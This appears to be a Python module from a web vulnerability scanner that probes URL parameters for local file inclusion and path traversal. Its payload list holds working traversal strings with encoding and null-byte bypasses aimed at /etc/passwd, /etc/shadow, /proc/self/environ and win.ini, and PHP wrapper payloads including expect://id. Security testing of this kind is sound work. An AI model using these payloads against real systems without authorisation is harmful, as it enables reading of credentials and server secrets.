"""Local File Inclusion / Path Traversal detection with extensive bypass payloads."""

import re
from typing import List
from modules.base import BaseModule
from core.config import Finding

LFI_PAYLOADS = [
    # Standard Linux
    ("../../../../../../../etc/passwd", r"root:.*?:0:0:", "linux_basic", "linux"),
    ("../../../../../../../../etc/passwd", r"root:.*?:0:0:", "linux_deep", "linux"),
    # Encoding bypasses
    ("....//....//....//....//etc/passwd", r"root:.*?:0:0:", "linux_double_dot_bypass", "linux"),
    ("..%2f..%2f..%2f..%2fetc%2fpasswd", r"root:.*?:0:0:", "linux_url_encoded", "linux"),
    ("..%252f..%252f..%252f..%252fetc%252fpasswd", r"root:.*?:0:0:", "linux_double_encoded", "linux"),
    ("%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", r"root:.*?:0:0:", "linux_dot_encoded", "linux"),
    ("%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", r"root:.*?:0:0:", "linux_full_encoded", "linux"),
    ("..%c0%af..%c0%af..%c0%afetc/passwd", r"root:.*?:0:0:", "linux_overlong_utf8", "linux"),
    ("..%ef%bc%8f..%ef%bc%8fetc/passwd", r"root:.*?:0:0:", "linux_fullwidth_slash", "linux"),
    # Null byte
    ("../../../etc/passwd%00", r"root:.*?:0:0:", "linux_null_byte", "linux"),
    ("../../../etc/passwd%00.jpg", r"root:.*?:0:0:", "linux_null_byte_ext", "linux"),
    ("../../../etc/passwd%00.html", r"root:.*?:0:0:", "linux_null_byte_html", "linux"),
    # PHP wrappers
    ("php://filter/convert.base64-encode/resource=index", r"^[A-Za-z0-9+/=]{20,}", "php_filter_b64", "php"),
    ("php://filter/convert.base64-encode/resource=../config", r"^[A-Za-z0-9+/=]{20,}", "php_filter_config", "php"),
    ("php://filter/read=string.rot13/resource=index.php", r".*", "php_filter_rot13", "php"),
    ("php://input", r".*", "php_input", "php"),
    ("expect://id", r"uid=", "php_expect", "php"),
    ("data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==", r"phpinfo", "php_data_wrapper", "php"),
    # File protocol
    ("file:///etc/passwd", r"root:.*?:0:0:", "file_protocol_linux", "linux"),
    ("file:///c:/windows/win.ini", r"for 16-bit app support", "file_protocol_windows", "windows"),
    # Standard Windows
    ("..\\..\\..\\..\\windows\\win.ini", r"for 16-bit app support", "win_backslash", "windows"),
    ("....\\\\....\\\\....\\\\windows\\\\win.ini", r"for 16-bit app support", "win_double_backslash", "windows"),
    ("..%5c..%5c..%5c..%5cwindows%5cwin.ini", r"for 16-bit app support", "win_encoded_backslash", "windows"),
    ("..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", r"localhost", "win_hosts", "windows"),
    # Interesting Linux files
    ("../../../etc/shadow", r"root:[\$\*!]", "linux_shadow", "linux"),
    ("../../../etc/hosts", r"127\.0\.0\.1|localhost", "linux_hosts", "linux"),
    ("../../../proc/self/environ", r"(PATH|HOME|USER)=", "linux_proc_environ", "linux"),
    ("../../../proc/self/cmdline", r".*", "linux_proc_cmdline", "linux"),
    ("../../../etc/nginx/nginx.conf", r"(server|location|root|proxy_pass)", "linux_nginx_conf", "linux"),
    ("../../../etc/apache2/apache2.conf", r"(ServerRoot|DocumentRoot|Listen)", "linux_apache_conf", "linux"),
    # Java-specific
    ("WEB-INF/web.xml", r"<web-app", "java_web_xml", "java"),
    ("WEB-INF/classes/application.properties", r"(spring|server\.port|datasource)", "java_spring_props", "java"),
    # Dot-dot-slash with absolute path prefix
    ("/..../....//....//etc/passwd", r"root:.*?:0:0:", "linux_abs_prefix", "linux"),
    ("./../../../../etc/passwd", r"root:.*?:0:0:", "linux_dot_prefix", "linux"),
]


class LFIModule(BaseModule):
    name = "lfi"
    description = "Local File Inclusion / Path Traversal (30+ bypass techniques)"

    async def scan(self, url: str) -> List[Finding]:
        findings = []
        params = self._extract_params(url)
        if not params:
            return findings

        file_keywords = [
            "file", "path", "page", "include", "doc", "folder", "dir",
            "template", "view", "content", "load", "read", "fetch", "url",
            "src", "img", "image", "lang", "module", "name", "download",
            "resource", "val", "cat", "action", "board", "date",
            "detail", "display", "prefix", "filePath", "fileName",
        ]

        file_params = [p for p in params if any(kw in p.lower() for kw in file_keywords)]
        test_params = file_params if file_params else list(params.keys())

        for param in test_params:
            for payload, pattern, payload_name, os_type in LFI_PAYLOADS:
                self._log_payload(payload_name, url)
                test_url = self._replace_param(url, param, payload)
                resp = await self.http.get(test_url)

                if resp.error:
                    self._log_payload_err(payload_name, resp.error)
                    continue

                if re.search(pattern, resp.text):
                    self._log_hit(payload_name, url)

                    if "passwd" in payload or "shadow" in payload or "win.ini" in payload:
                        sev = "critical"
                    elif "php://" in payload or "proc/" in payload:
                        sev = "high"
                    else:
                        sev = "high"

                    findings.append(self._make_finding(
                        severity=sev,
                        title=f"Path Traversal / LFI ({payload_name})",
                        url=url,
                        description=f"Local file inclusion via parameter '{param}' using {os_type} technique. "
                                    f"Bypass method: {payload_name}. "
                                    f"Attacker can read arbitrary files from the server.",
                        evidence=resp.text[:300],
                        param=param, payload=payload,
                        remediation="Whitelist allowed files. Never use user input in file paths. "
                                    "Use chroot jails. Disable PHP wrappers in php.ini.",
                        cwe="CWE-22", owasp="A01:2025 Broken Access Control", cvss=7.5,
                        references=["https://owasp.org/www-community/attacks/Path_Traversal"],
                    ))
                    return findings  # One finding per param is enough

        return findings
